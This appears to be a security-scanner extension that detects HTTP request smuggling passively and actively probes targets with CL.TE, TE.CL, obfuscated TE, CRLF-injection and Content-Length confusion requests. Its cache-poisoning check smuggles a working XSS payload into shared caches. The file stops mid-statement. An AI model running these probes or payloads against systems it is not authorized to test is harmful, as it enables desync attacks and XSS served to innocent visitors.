// Request Smuggler — HTTP request smuggling detection + active probing
// Passive: Detects TE/CL conflicts, obfuscated TE headers, HTTP/2 downgrade, Via/CDN indicators.
// Active: CL.TE, TE.CL, TE.TE, CR/LF normalization, CL confusion, cache poisoning, H2 desync.

registerExtenderCallbacks({
    extensionName: "Request Smuggler",
    extensionDescription: "Detects HTTP request smuggling indicators and actively probes for CL.TE, TE.CL, TE.TE desync, CR/LF normalization, CL confusion, cache poisoning confirmation, and HTTP/2 desync",
    extensionVersion: "3.0.0",
    extensionAuthor: "Pry"
});

function getHeader(headers, name) {
    if (!headers) return null;
    var keys = Object.keys(headers);
    var lower = name.toLowerCase();
    for (var i = 0; i < keys.length; i++) {
        if (keys[i].toLowerCase() === lower) {
            return headers[keys[i]];
        }
    }
    return null;
}

function getAllHeaderVariants(headers, name) {
    var results = [];
    if (!headers) return results;
    var keys = Object.keys(headers);
    var lower = name.toLowerCase();
    for (var i = 0; i < keys.length; i++) {
        if (keys[i].toLowerCase() === lower) {
            results.push({ key: keys[i], value: headers[keys[i]] });
        }
    }
    return results;
}

function getHost(url) {
    var match = /^https?:\/\/([^\/\?#]+)/i.exec(url);
    return match ? match[1] : "";
}

function getPath(url) {
    var match = /^https?:\/\/[^\/]+(\/[^?#]*)/i.exec(url);
    return match ? match[1] : "/";
}

function getScheme(url) {
    var match = /^(https?):\/\//i.exec(url);
    return match ? match[1] : "http";
}

function copyHeaders(src) {
    var dest = {};
    var keys = Object.keys(src);
    for (var i = 0; i < keys.length; i++) {
        dest[keys[i]] = src[keys[i]];
    }
    return dest;
}

// ========== PASSIVE DETECTION ==========

callbacks.addScannerCheck({
    passiveAuditRequest: function(req, resp) {
        if (!req || !req.url) return [];

        var url = req.url;
        var issues = [];

        var reqHeaders = req.headers || {};
        var respHeaders = (resp && resp.headers) ? resp.headers : {};

        var reqTE = getHeader(reqHeaders, "Transfer-Encoding");
        var reqCL = getHeader(reqHeaders, "Content-Length");
        var respTE = getHeader(respHeaders, "Transfer-Encoding");
        var respCL = getHeader(respHeaders, "Content-Length");

        // TE + CL conflict in request
        if (reqTE && reqCL) {
            issues.push({
                name: "HTTP Request Smuggling: TE+CL Conflict in Request",
                detail: "Request to " + url + " contains both Transfer-Encoding (" + reqTE + ") and " +
                    "Content-Length (" + reqCL + ") headers. This is the primary indicator of request smuggling " +
                    "vulnerability. Front-end and back-end servers may parse the request differently.",
                severity: "high",
                confidence: "firm",
                remediation: "Ensure the server normalizes requests to use only one of TE or CL. Reject ambiguous requests.",
                url: url
            });
        }

        // TE + CL conflict in response
        if (respTE && respCL) {
            issues.push({
                name: "HTTP Request Smuggling: TE+CL Conflict in Response",
                detail: "Response from " + url + " contains both Transfer-Encoding (" + respTE + ") and " +
                    "Content-Length (" + respCL + ") headers. This may indicate the server is vulnerable to " +
                    "response smuggling or desync attacks.",
                severity: "high",
                confidence: "firm",
                remediation: "Configure the server to use only one message framing mechanism per response.",
                url: url
            });
        }

        // Check for obfuscated Transfer-Encoding values
        if (reqTE) {
            var teValue = reqTE.toLowerCase();
            var obfuscated = false;
            if (teValue.indexOf("chunked") !== -1 && teValue !== "chunked") {
                obfuscated = true;
            }
            if (teValue.indexOf("\t") !== -1 || teValue.indexOf(" chunked") !== -1) {
                obfuscated = true;
            }
            if (teValue.indexOf(",") !== -1) {
                obfuscated = true;
            }

            if (obfuscated) {
                issues.push({
                    name: "HTTP Request Smuggling: Obfuscated Transfer-Encoding",
                    detail: "Request to " + url + " contains an obfuscated Transfer-Encoding header: '" + reqTE + "'. " +
                        "Different servers may interpret this differently, enabling TE.TE desync attacks.",
                    severity: "high",
                    confidence: "firm",
                    remediation: "Normalize Transfer-Encoding headers. Reject requests with non-standard TE values.",
                    url: url
                });
            }
        }

        // Check for HTTP/2 downgrade indicators
        if (resp && resp.headers) {
            var via = getHeader(respHeaders, "Via");
            if (via) {
                var hasH2 = via.indexOf("2") !== -1 || via.indexOf("h2") !== -1;
                var hasHTTP11 = via.indexOf("1.1") !== -1;

                if (hasH2 && hasHTTP11) {
                    issues.push({
                        name: "HTTP/2 Downgrade Detected",
                        detail: "Response from " + url + " has Via header indicating HTTP/2 to HTTP/1.1 downgrade: " + via + ". " +
                            "HTTP/2 downgrading can enable H2.CL and H2.TE desync attacks when the front-end uses HTTP/2 " +
                            "but the back-end uses HTTP/1.1.",
                        severity: "high",
                        confidence: "tentative",
                        remediation: "Use end-to-end HTTP/2. If downgrading is necessary, ensure proper request normalization.",
                        url: url
                    });
                }
            }
        }

        // Check for smuggled request indicators in response body
        if (resp && resp.body) {
            var smuggleIndicators = [
                { pattern: /HTTP\/1\.[01]\s+\d{3}/g, name: "HTTP response line in body" },
                { pattern: /0\r\n\r\n/g, name: "Chunked terminator in body" }
            ];

            for (var si = 0; si < smuggleIndicators.length; si++) {
                smuggleIndicators[si].pattern.lastIndex = 0;
                if (smuggleIndicators[si].pattern.test(resp.body)) {
                    issues.push({
                        name: "Potential Request Smuggling Evidence: " + smuggleIndicators[si].name,
                        detail: "Response body from " + url + " contains " + smuggleIndicators[si].name + ". " +
                            "This may indicate successful request smuggling where a second response is embedded in the body.",
                        severity: "high",
                        confidence: "tentative",
                        remediation: "Investigate for request smuggling. Test with CL.TE and TE.CL payloads.",
                        url: url
                    });
                }
            }
        }

        // Enhanced: detect Via headers indicating multi-tier architecture
        if (resp && resp.headers) {
            var proxyIndicators = [];
            if (getHeader(respHeaders, "Via")) proxyIndicators.push("Via: " + getHeader(respHeaders, "Via"));
            if (getHeader(respHeaders, "X-Forwarded-For")) proxyIndicators.push("X-Forwarded-For");
            if (getHeader(respHeaders, "X-Forwarded-Host")) proxyIndicators.push("X-Forwarded-Host");
            if (getHeader(respHeaders, "X-Cache")) proxyIndicators.push("X-Cache: " + getHeader(respHeaders, "X-Cache"));
            if (getHeader(respHeaders, "CF-RAY")) proxyIndicators.push("CF-RAY (Cloudflare)");
            if (getHeader(respHeaders, "X-Amz-Cf-Id")) proxyIndicators.push("X-Amz-Cf-Id (CloudFront)");
            if (getHeader(respHeaders, "X-Served-By")) proxyIndicators.push("X-Served-By: " + getHeader(respHeaders, "X-Served-By"));
            if (getHeader(respHeaders, "X-Varnish")) proxyIndicators.push("X-Varnish: " + getHeader(respHeaders, "X-Varnish"));
            if (getHeader(respHeaders, "X-Cache-Hits")) proxyIndicators.push("X-Cache-Hits: " + getHeader(respHeaders, "X-Cache-Hits"));
            if (getHeader(respHeaders, "Age")) proxyIndicators.push("Age: " + getHeader(respHeaders, "Age"));
            if (getHeader(respHeaders, "X-CDN")) proxyIndicators.push("X-CDN: " + getHeader(respHeaders, "X-CDN"));
            if (getHeader(respHeaders, "X-Akamai-Request-ID")) proxyIndicators.push("Akamai");
            if (getHeader(respHeaders, "X-Azure-Ref")) proxyIndicators.push("Azure Front Door");
            if (getHeader(respHeaders, "Fly-Request-Id")) proxyIndicators.push("Fly.io");
            if (getHeader(respHeaders, "X-Fastly-Request-ID")) proxyIndicators.push("Fastly");

            if (proxyIndicators.length >= 2) {
                issues.push({
                    name: "Multi-Tier Architecture Detected (Smuggling Target)",
                    detail: "Response from " + url + " shows proxy/CDN indicators: " + proxyIndicators.join(", ") + ". " +
                        "Multi-tier architectures (CDN/load balancer + origin) are the primary target for request smuggling attacks.",
                    severity: "info",
                    confidence: "certain",
                    remediation: "Ensure all tiers handle TE/CL headers consistently. Consider using HTTP/2 end-to-end.",
                    url: url
                });
            }

            // Enhanced: detect CDN headers suggesting cache layers
            var cacheEvidence = [];
            if (getHeader(respHeaders, "X-Cache")) cacheEvidence.push("X-Cache");
            if (getHeader(respHeaders, "X-Cache-Hits")) cacheEvidence.push("X-Cache-Hits");
            if (getHeader(respHeaders, "Age")) cacheEvidence.push("Age");
            if (getHeader(respHeaders, "Cache-Control")) cacheEvidence.push("Cache-Control");
            if (getHeader(respHeaders, "CF-Cache-Status")) cacheEvidence.push("CF-Cache-Status");
            if (getHeader(respHeaders, "X-Varnish")) cacheEvidence.push("Varnish");

            if (cacheEvidence.length >= 2) {
                issues.push({
                    name: "Cache Layer Detected (Cache Poisoning Target)",
                    detail: "Response from " + url + " shows cache-related headers: " + cacheEvidence.join(", ") + ". " +
                        "If request smuggling is confirmed, cache poisoning attacks may be possible.",
                    severity: "info",
                    confidence: "certain",
                    remediation: "Review caching configuration. Ensure no unkeyed headers affect cached responses.",
                    url: url
                });
            }
        }

        if (issues.length > 0) {
            callbacks.printOutput("[Request Smuggler] Found " + issues.length + " smuggling indicator(s) at " + url);
        }
        return issues;
    }
});

// ========== ACTIVE CONTEXT MENU HANDLERS ==========

// --- Test HTTP Request Smuggling (CL.TE, TE.CL, TE.TE) ---

callbacks.addContextMenuItem("Test HTTP Request Smuggling", "test-smuggling");
callbacks.registerContextMenuHandler("test-smuggling", function(targetURL, requestData) {
    callbacks.printOutput("\n[Request Smuggler] === Testing HTTP Request Smuggling on " + targetURL + " ===");
    callbacks.printOutput("[Request Smuggler] NOTE: These are safe informational probes. They detect desync potential via timing and response analysis.");

    var host = getHost(targetURL);
    var originalHeaders = (requestData && requestData.headers) ? requestData.headers : {};
    var findings = [];

    // Step 1: Baseline timing
    callbacks.printOutput("[Request Smuggler] Fetching baseline response...");
    var baselineStart = Date.now();
    var baseline = helpers.makeHttpRequest("GET", targetURL, originalHeaders, "");
    var baselineTime = Date.now() - baselineStart;
    if (!baseline || !baseline.status) {
        callbacks.printOutput("[Request Smuggler] ERROR: Could not reach target.");
        return null;
    }
    callbacks.printOutput("[Request Smuggler] Baseline: HTTP " + baseline.status + " in " + baselineTime + "ms");

    // Step 2: Check for multi-tier architecture
    var hasProxy = false;
    var proxyEvidence = [];
    if (baseline.headers) {
        var proxyHdrs = ["Via", "X-Cache", "X-Forwarded-For", "CF-RAY", "X-Amz-Cf-Id", "X-Served-By", "X-Varnish"];
        for (var ph = 0; ph < proxyHdrs.length; ph++) {
            var pv = getHeader(baseline.headers, proxyHdrs[ph]);
            if (pv) {
                hasProxy = true;
                proxyEvidence.push(proxyHdrs[ph] + ": " + pv);
            }
        }
    }
    if (hasProxy) {
        callbacks.printOutput("[Request Smuggler] Multi-tier architecture detected: " + proxyEvidence.join(", "));
    } else {
        callbacks.printOutput("[Request Smuggler] No obvious proxy/CDN headers detected. Smuggling may still be possible.");
    }

    // Step 3: CL.TE detection probe
    callbacks.printOutput("[Request Smuggler] Testing CL.TE desync probe...");
    var clteHeaders = copyHeaders(originalHeaders);
    clteHeaders["Content-Type"] = "application/x-www-form-urlencoded";
    clteHeaders["Content-Length"] = "4";
    clteHeaders["Transfer-Encoding"] = "chunked";

    var clteBody = "1\r\nZ\r\nQ";

    var clteStart = Date.now();
    var clteResp = helpers.makeHttpRequest("POST", targetURL, clteHeaders, clteBody);
    var clteTime = Date.now() - clteStart;

    if (clteResp) {
        callbacks.printOutput("[Request Smuggler] CL.TE probe: HTTP " + clteResp.status + " in " + clteTime + "ms");

        if (clteTime > baselineTime + 5000) {
            callbacks.printOutput("[Request Smuggler] FINDING: CL.TE desync detected! Response was " + (clteTime - baselineTime) + "ms slower than baseline.");
            helpers.reportFinding(
                "HTTP Request Smuggling: CL.TE Desync Detected",
                "high",
                "A CL.TE desync was detected at " + targetURL + ". The probe request with conflicting " +
                "Content-Length and Transfer-Encoding headers caused a " + clteTime + "ms response time " +
                "(baseline: " + baselineTime + "ms), indicating the back-end parsed Transfer-Encoding while " +
                "the front-end parsed Content-Length.\n" +
                "Proxy evidence: " + (proxyEvidence.length > 0 ? proxyEvidence.join(", ") : "none detected"),
                targetURL
            );
            findings.push({ name: "CL.TE desync", severity: "high", url: targetURL });
        }

        if (clteResp.status === 400 || clteResp.status === 501) {
            callbacks.printOutput("[Request Smuggler] Note: Server returned " + clteResp.status + " which may indicate TE/CL conflict handling.");
        }
    }

    // Step 4: TE.CL detection probe
    callbacks.printOutput("[Request Smuggler] Testing TE.CL desync probe...");
    var teclHeaders = copyHeaders(originalHeaders);
    teclHeaders["Content-Type"] = "application/x-www-form-urlencoded";
    teclHeaders["Content-Length"] = "100";
    teclHeaders["Transfer-Encoding"] = "chunked";

    var teclBody = "0\r\n\r\n";

    var teclStart = Date.now();
    var teclResp = helpers.makeHttpRequest("POST", targetURL, teclHeaders, teclBody);
    var teclTime = Date.now() - teclStart;

    if (teclResp) {
        callbacks.printOutput("[Request Smuggler] TE.CL probe: HTTP " + teclResp.status + " in " + teclTime + "ms");

        if (teclTime > baselineTime + 5000) {
            callbacks.printOutput("[Request Smuggler] FINDING: TE.CL desync detected! Response was " + (teclTime - baselineTime) + "ms slower than baseline.");
            helpers.reportFinding(
                "HTTP Request Smuggling: TE.CL Desync Detected",
                "high",
                "A TE.CL desync was detected at " + targetURL + ". The probe request caused a " +
                teclTime + "ms response time (baseline: " + baselineTime + "ms), indicating the front-end " +
                "parsed Transfer-Encoding while the back-end parsed Content-Length.\n" +
                "Proxy evidence: " + (proxyEvidence.length > 0 ? proxyEvidence.join(", ") : "none detected"),
                targetURL
            );
            findings.push({ name: "TE.CL desync", severity: "high", url: targetURL });
        }
    }

    // Step 5: TE.TE obfuscation test
    callbacks.printOutput("[Request Smuggler] Testing TE.TE obfuscation variants...");
    var teObfuscations = [
        { te: "chunked", desc: "Standard chunked" },
        { te: " chunked", desc: "Leading space" },
        { te: "chunked, cow", desc: "Extra value after chunked" },
        { te: "cow, chunked", desc: "Extra value before chunked" },
        { te: "\tchunked", desc: "Tab prefix" },
        { te: "Chunked", desc: "Capitalized" }
    ];

    for (var te = 0; te < teObfuscations.length; te++) {
        var teVariant = teObfuscations[te];
        var teHeaders = copyHeaders(originalHeaders);
        teHeaders["Content-Type"] = "application/x-www-form-urlencoded";
        teHeaders["Transfer-Encoding"] = teVariant.te;
        teHeaders["Content-Length"] = "5";

        var teResp = helpers.makeHttpRequest("POST", targetURL, teHeaders, "0\r\n\r\n");
        if (teResp) {
            if (teResp.status !== baseline.status && teResp.status !== 400 && teResp.status !== 501) {
                callbacks.printOutput("[Request Smuggler] TE obfuscation '" + teVariant.desc + "' caused different response: HTTP " + teResp.status);
                findings.push({ name: "TE obfuscation: " + teVariant.desc, severity: "medium", url: targetURL });
            }
        }
    }

    if (findings.length > 0) {
        callbacks.printOutput("[Request Smuggler] RESULTS: " + findings.length + " potential smuggling vector(s) found.");
    } else {
        callbacks.printOutput("[Request Smuggler] No smuggling vectors detected. Server appears to handle TE/CL consistently.");
    }

    callbacks.printOutput("[Request Smuggler] === Smuggling test complete: " + findings.length + " finding(s) ===\n");
    return findings.length > 0 ? findings : null;
});

// --- Test CR/LF Normalization ---

callbacks.addContextMenuItem("Test CR/LF Normalization", "test-crlf");
callbacks.registerContextMenuHandler("test-crlf", function(targetURL, requestData) {
    callbacks.printOutput("\n[Request Smuggler] === Testing CR/LF Normalization on " + targetURL + " ===");

    var originalHeaders = (requestData && requestData.headers) ? requestData.headers : {};
    var findings = [];

    // Baseline
    var baseline = helpers.makeHttpRequest("GET", targetURL, originalHeaders, "");
    if (!baseline || !baseline.status) {
        callbacks.printOutput("[Request Smuggler] ERROR: Could not reach target.");
        return null;
    }
    callbacks.printOutput("[Request Smuggler] Baseline: HTTP " + baseline.status);

    // Test 1: Bare \n (LF only) in header values
    callbacks.printOutput("[Request Smuggler] Testing bare LF in header value...");
    var lfHeaders = copyHeaders(originalHeaders);
    lfHeaders["X-Test-CRLF"] = "test\nX-Injected: true";
    var lfResp = helpers.makeHttpRequest("GET", targetURL, lfHeaders, "");
    if (lfResp) {
        callbacks.printOutput("[Request Smuggler] Bare LF response: HTTP " + lfResp.status);
        if (lfResp.status !== baseline.status) {
            callbacks.printOutput("[Request Smuggler] Different status with bare LF -- normalization inconsistency detected.");
            findings.push({ name: "Bare LF normalization inconsistency", severity: "medium" });
        }
        // Check if injected header was processed
        if (lfResp.headers && getHeader(lfResp.headers, "X-Injected")) {
            callbacks.printOutput("[Request Smuggler] FINDING: Header injection via bare LF succeeded!");
            helpers.reportFinding(
                "CRLF Injection via Bare LF",
                "high",
                "Header injection via bare LF (\\n) was successful at " + targetURL + ". The server or front-end " +
                "normalizes bare LF as a header delimiter, enabling header injection attacks.",
                targetURL
            );
            findings.push({ name: "Bare LF header injection", severity: "high" });
        }
    }

    // Test 2: Bare \r (CR only) in header values
    callbacks.printOutput("[Request Smuggler] Testing bare CR in header value...");
    var crHeaders = copyHeaders(originalHeaders);
    crHeaders["X-Test-CRLF"] = "test\rX-Injected: true";
    var crResp = helpers.makeHttpRequest("GET", targetURL, crHeaders, "");
    if (crResp) {
        callbacks.printOutput("[Request Smuggler] Bare CR response: HTTP " + crResp.status);
        if (crResp.status !== baseline.status) {
            callbacks.printOutput("[Request Smuggler] Different status with bare CR -- normalization inconsistency detected.");
            findings.push({ name: "Bare CR normalization inconsistency", severity: "medium" });
        }
    }

    // Test 3: \r\n in Transfer-Encoding value to split header
    callbacks.printOutput("[Request Smuggler] Testing CRLF injection in Transfer-Encoding value...");
    var teCrlfHeaders = copyHeaders(originalHeaders);
    teCrlfHeaders["Transfer-Encoding"] = "chunked\r\nContent-Length: 0";
    teCrlfHeaders["Content-Length"] = "5";
    var teCrlfResp = helpers.makeHttpRequest("POST", targetURL, teCrlfHeaders, "0\r\n\r\n");
    if (teCrlfResp) {
        callbacks.printOutput("[Request Smuggler] TE CRLF injection response: HTTP " + teCrlfResp.status);
        if (teCrlfResp.status !== baseline.status && teCrlfResp.status !== 400) {
            callbacks.printOutput("[Request Smuggler] FINDING: CRLF in TE header caused different response!");
            helpers.reportFinding(
                "CRLF Injection in Transfer-Encoding Header",
                "high",
                "Injecting CRLF into the Transfer-Encoding header at " + targetURL + " caused an abnormal response " +
                "(HTTP " + teCrlfResp.status + " vs baseline " + baseline.status + "). This may enable request smuggling.",
                targetURL
            );
            findings.push({ name: "CRLF in TE header", severity: "high" });
        }
    }

    // Test 4: \r\n\r\n (double CRLF) in URL path to terminate headers early
    callbacks.printOutput("[Request Smuggler] Testing double CRLF in request...");
    var dblCrlfHeaders = copyHeaders(originalHeaders);
    dblCrlfHeaders["X-Test"] = "val\r\n\r\nSMUGGLED";
    var dblCrlfResp = helpers.makeHttpRequest("GET", targetURL, dblCrlfHeaders, "");
    if (dblCrlfResp) {
        callbacks.printOutput("[Request Smuggler] Double CRLF response: HTTP " + dblCrlfResp.status);
        if (dblCrlfResp.body && dblCrlfResp.body.indexOf("SMUGGLED") !== -1) {
            callbacks.printOutput("[Request Smuggler] FINDING: Smuggled content appeared in response!");
            findings.push({ name: "Double CRLF smuggling", severity: "high" });
        }
    }

    if (findings.length === 0) {
        callbacks.printOutput("[Request Smuggler] Result: No CR/LF normalization issues detected.");
    } else {
        callbacks.printOutput("[Request Smuggler] Result: " + findings.length + " CR/LF issue(s) found.");
    }
    callbacks.printOutput("[Request Smuggler] === CR/LF Normalization test complete ===\n");
    return findings.length > 0 ? findings : null;
});

// --- Test TE Obfuscation Extended ---

callbacks.addContextMenuItem("Test TE Obfuscation Extended", "test-te-obfuscation");
callbacks.registerContextMenuHandler("test-te-obfuscation", function(targetURL, requestData) {
    callbacks.printOutput("\n[Request Smuggler] === Extended TE Obfuscation Test on " + targetURL + " ===");

    var originalHeaders = (requestData && requestData.headers) ? requestData.headers : {};
    var findings = [];

    // Baseline
    var baselineStart = Date.now();
    var baseline = helpers.makeHttpRequest("GET", targetURL, originalHeaders, "");
    var baselineTime = Date.now() - baselineStart;
    if (!baseline || !baseline.status) {
        callbacks.printOutput("[Request Smuggler] ERROR: Could not reach target.");
        return null;
    }
    callbacks.printOutput("[Request Smuggler] Baseline: HTTP " + baseline.status + " in " + baselineTime + "ms");

    var obfuscations = [
        { te: "chunked\r\n\r\n", desc: "Double CRLF after chunked" },
        { te: "cow\r\nTransfer-Encoding: chunked", desc: "TE value cow, then second TE: chunked" },
        { te: "\tchunked", desc: "Tab before chunked" },
        { te: "chunked; x=1", desc: "Chunked with parameter" },
        { te: " chunked", desc: "Leading space before chunked" },
        { te: "chunked ", desc: "Trailing space after chunked" },
        { te: "chunked\t", desc: "Trailing tab after chunked" },
        { te: ",chunked", desc: "Leading comma" },
        { te: "chunked,", desc: "Trailing comma" },
        { te: "identity, chunked", desc: "Identity then chunked" },
        { te: "chunked, identity", desc: "Chunked then identity" },
        { te: "CHUNKED", desc: "All uppercase" },
        { te: "ChUnKeD", desc: "Mixed case" },
        { te: "chu\tnked", desc: "Tab in middle of chunked" },
        { te: "chunk ed", desc: "Space in middle of chunked" },
        { te: "x]chunked", desc: "Invalid prefix" }
    ];

    for (var i = 0; i < obfuscations.length; i++) {
        var obf = obfuscations[i];
        callbacks.printOutput("[Request Smuggler] Testing: " + obf.desc + "...");

        var teHeaders = copyHeaders(originalHeaders);
        teHeaders["Content-Type"] = "application/x-www-form-urlencoded";
        teHeaders["Transfer-Encoding"] = obf.te;
        teHeaders["Content-Length"] = "5";

        var teStart = Date.now();
        var teResp = helpers.makeHttpRequest("POST", targetURL, teHeaders, "0\r\n\r\n");
        var teTime = Date.now() - teStart;

        if (teResp) {
            var statusDiff = teResp.status !== baseline.status;
            var timeDiff = teTime > baselineTime + 5000;
            var marker = "";
            if (statusDiff) marker = marker + " [STATUS_DIFF:" + teResp.status + "]";
            if (timeDiff) marker = marker + " [TIMING_DIFF:" + teTime + "ms]";

            if (statusDiff || timeDiff) {
                callbacks.printOutput("[Request Smuggler] '" + obf.desc + "': HTTP " + teResp.status + " in " + teTime + "ms" + marker);
                helpers.reportFinding(
                    "TE Obfuscation Inconsistency: " + obf.desc,
                    "medium",
                    "TE obfuscation variant '" + obf.desc + "' (value: '" + obf.te + "') caused an anomalous response " +
                    "at " + targetURL + " (HTTP " + teResp.status + " in " + teTime + "ms, baseline: HTTP " +
                    baseline.status + " in " + baselineTime + "ms). This indicates front-end/back-end TE parsing inconsistency.",
                    targetURL
                );
                findings.push({ name: obf.desc, severity: "medium" });
            } else {
                callbacks.printOutput("[Request Smuggler] '" + obf.desc + "': HTTP " + teResp.status + " (normal)");
            }
        }
    }

    if (findings.length === 0) {
        callbacks.printOutput("[Request Smuggler] Result: No TE obfuscation inconsistencies detected.");
    } else {
        callbacks.printOutput("[Request Smuggler] Result: " + findings.length + " TE obfuscation inconsistency(ies) found.");
    }
    callbacks.printOutput("[Request Smuggler] === Extended TE Obfuscation test complete ===\n");
    return findings.length > 0 ? findings : null;
});

// --- Test CL Confusion ---

callbacks.addContextMenuItem("Test CL Confusion", "test-cl-confusion");
callbacks.registerContextMenuHandler("test-cl-confusion", function(targetURL, requestData) {
    callbacks.printOutput("\n[Request Smuggler] === CL Confusion Test on " + targetURL + " ===");

    var originalHeaders = (requestData && requestData.headers) ? requestData.headers : {};
    var testBody = "test=value";
    var correctCL = String(testBody.length);
    var findings = [];

    // Baseline
    var blHeaders = copyHeaders(originalHeaders);
    blHeaders["Content-Type"] = "application/x-www-form-urlencoded";
    blHeaders["Content-Length"] = correctCL;
    var baseline = helpers.makeHttpRequest("POST", targetURL, blHeaders, testBody);
    if (!baseline || !baseline.status) {
        callbacks.printOutput("[Request Smuggler] ERROR: Could not reach target.");
        return null;
    }
    callbacks.printOutput("[Request Smuggler] Baseline: HTTP " + baseline.status);

    var clVariants = [
        { cl: " " + correctCL, desc: "Leading space" },
        { cl: correctCL + " ", desc: "Trailing space" },
        { cl: "\t" + correctCL, desc: "Leading tab" },
        { cl: "+0" + correctCL, desc: "+0 prefix" },
        { cl: "0" + correctCL, desc: "Leading zero" },
        { cl: correctCL + ".0", desc: "Decimal notation" },
        { cl: correctCL + "e0", desc: "Scientific notation (e0)" },
        { cl: "0x" + parseInt(correctCL, 10).toString(16), desc: "Hex notation" },
        { cl: " " + correctCL + " ", desc: "Leading + trailing space" },
        { cl: correctCL + "\t", desc: "Trailing tab" },
        { cl: "-1", desc: "Negative value" },
        { cl: "99999", desc: "Oversized CL" },
        { cl: "0", desc: "Zero CL with body" }
    ];

    for (var i = 0; i < clVariants.length; i++) {
        var variant = clVariants[i];
        callbacks.printOutput("[Request Smuggler] Testing CL: '" + variant.cl + "' (" + variant.desc + ")...");

        var clHeaders = copyHeaders(originalHeaders);
        clHeaders["Content-Type"] = "application/x-www-form-urlencoded";
        clHeaders["Content-Length"] = variant.cl;

        var clStart = Date.now();
        var clResp = helpers.makeHttpRequest("POST", targetURL, clHeaders, testBody);
        var clTime = Date.now() - clStart;

        if (clResp) {
            if (clResp.status !== baseline.status && clResp.status !== 400 && clResp.status !== 411) {
                callbacks.printOutput("[Request Smuggler] FINDING: CL '" + variant.desc + "' caused HTTP " + clResp.status + " (expected " + baseline.status + ")");
                helpers.reportFinding(
                    "Content-Length Confusion: " + variant.desc,
                    "medium",
                    "Content-Length value '" + variant.cl + "' (" + variant.desc + ") at " + targetURL + " caused " +
                    "HTTP " + clResp.status + " (baseline: " + baseline.status + "). This CL parsing inconsistency " +
                    "between front-end and back-end may enable request smuggling.",
                    targetURL
                );
                findings.push({ name: variant.desc, severity: "medium" });
            } else if (clResp.status === baseline.status && (variant.desc === "Negative value" || variant.desc === "Scientific notation (e0)" || variant.desc === "Hex notation")) {
                // These should normally be rejected, so acceptance is noteworthy
                callbacks.printOutput("[Request Smuggler] NOTE: Server accepted unusual CL '" + variant.cl + "' -- potential normalization issue.");
                findings.push({ name: variant.desc + " (accepted)", severity: "low" });
            } else {
                callbacks.printOutput("[Request Smuggler] CL '" + variant.desc + "': HTTP " + clResp.status + " (expected)");
            }
        }
    }

    if (findings.length === 0) {
        callbacks.printOutput("[Request Smuggler] Result: No CL confusion issues detected.");
    } else {
        callbacks.printOutput("[Request Smuggler] Result: " + findings.length + " CL confusion issue(s) found.");
    }
    callbacks.printOutput("[Request Smuggler] === CL Confusion test complete ===\n");
    return findings.length > 0 ? findings : null;
});

// --- Confirm Cache Poisoning ---

callbacks.addContextMenuItem("Confirm Cache Poisoning", "test-cache-poison");
callbacks.registerContextMenuHandler("test-cache-poison", function(targetURL, requestData) {
    callbacks.printOutput("\n[Request Smuggler] === Cache Poisoning Confirmation Test on " + targetURL + " ===");
    callbacks.printOutput("[Request Smuggler] WARNING: This test attempts to verify cache poisoning via request smuggling. Use only on authorized targets.");

    var originalHeaders = (requestData && requestData.headers) ? requestData.headers : {};
    var host = getHost(targetURL);
    var path = getPath(targetURL);
    var findings = [];

    // Generate a unique marker for this test
    var marker = "pry-cache-test-" + Date.now();
    var xssPayload = "<img src=x onerror=alert('" + marker + "')>";

    // Step 1: Check if site has caching
    callbacks.printOutput("[Request Smuggler] Step 1: Checking for cache layer...");
    var resp1 = helpers.makeHttpRequest("GET", targetURL, originalHeaders, "");
    if (!resp1 || !resp1.headers) {
        callbacks.printOutput("[Request Smuggler] ERROR: Could not reach target.");
        return null;
    }

    var hasCaching = false;
    var cacheHeaders = ["X-Cache", "Age", "X-Cache-Hits", "CF-Cache-Status", "X-Varnish"];
    for (var ch = 0; ch < cacheHeaders.length; ch++) {
        var chVal = getHeader(resp1.headers, cacheHeaders[ch]);
        if (chVal) {
            callbacks.printOutput("[Request Smuggler] Cache header found: " + cacheHeaders[ch] + ": " + chVal);
            hasCaching = true;
        }
    }

    if (!hasCaching) {
        callbacks.printOutput("[Request Smuggler] No cache headers detected. Cache poisoning may not be applicable.");
        callbacks.printOutput("[Request Smuggler] Proceeding anyway (cache may exist without headers)...");
    }

    // Step 2: Attempt CL.TE smuggling with XSS payload in smuggled request
    callbacks.printOutput("[Request Smuggler] Step 2: Sending smuggled request with XSS payload...");

    // The smuggled request will try to make the next request to the same path
    // return our XSS payload
    var smuggledRequest = "GET " + path + " HTTP/1.1\r\n" +
        "Host: " + host + "\r\n" +
        "X-Smuggled: true\r\n" +
        "Content-Type: text/html\r\n" +
        "\r\n" + xssPayload;

    var smuggleBody = "0\r\n\r\n" + smuggledRequest;
    var smuggleHeaders = copyHeaders(originalHeaders);
    smuggleHeaders["Content-Type"] = "application/x-www-form-urlencoded";
    smuggleHeaders["Transfer-Encoding"] = "chunked";
    smuggleHeaders["Content-Length"] = String(smuggleBody.length);

    var smuggleResp = helpers.makeHttpRequest("POST", targetURL, smuggleHeaders, smuggleBody);
    if (smuggleResp) {
        callbacks.printOutput("[Request Smuggler] Smuggle attempt: HTTP " + smuggleResp.status);
    }

    // Step 3: Verify cache poisoning by fetching with a clean session
    callbacks.printOutput("[Request Smuggler] Step 3: Fetching URL from clean session to check cache...");

    // Wait briefly then fetch
    var verifyHeaders = { "Host": host, "User-Agent": "PrySmuggler/CacheVerify" };
    var verify1 = helpers.makeHttpRequest("GET", targetURL, verifyHeaders, "");
    if (verify1 && verify1.body && verify1.body.indexOf(marker) !== -1) {
        callbacks.printOutput("[Request Smuggler] FINDING: Cache poisoning CONFIRMED! XSS marker found in cached response.");
        helpers.reportFinding(
            "Cache Poisoning via Request Smuggling",
            "critical",
            "Cache poisoning was confirmed at " + targetURL + ". After sending a smuggled request containing " +
            "an XSS payload (marker: " + marker + "), a clean request to the same URL returned the injected content. " +
            "This means the cached response has been poisoned and all users visiting this URL will execute the payload.",
            targetURL
        );
        findings.push({ name: "Cache poisoning confirmed", severity: "critical" });
    } else {
        // Try again after a moment (some caches need the smuggled request to be processed)
        var verify2 = helpers.makeHttpRequest("GET", targetURL, verifyHeaders, "");
        if (verify2 && verify2.body && verify2.body.indexOf(marker) !== -1) {
            callbacks.printOutput("[Request Smuggler] FINDING: Cache poisoning CONFIRMED on second fetch!");
            helpers.reportFinding(
                "Cache Poisoning via Request Smuggling",
                "critical",
                "Cache poisoning confirmed at " + targetURL + " on second verification request. Marker: " + marker,
                targetURL
            );
            findings.push({ name: "Cache poisoning confirmed", severity: "critical" });
        } else {
            callbacks.printOutput("[Request Smuggler] Cache poisoning not confirmed. The smuggled request may not have reached the cache, " +
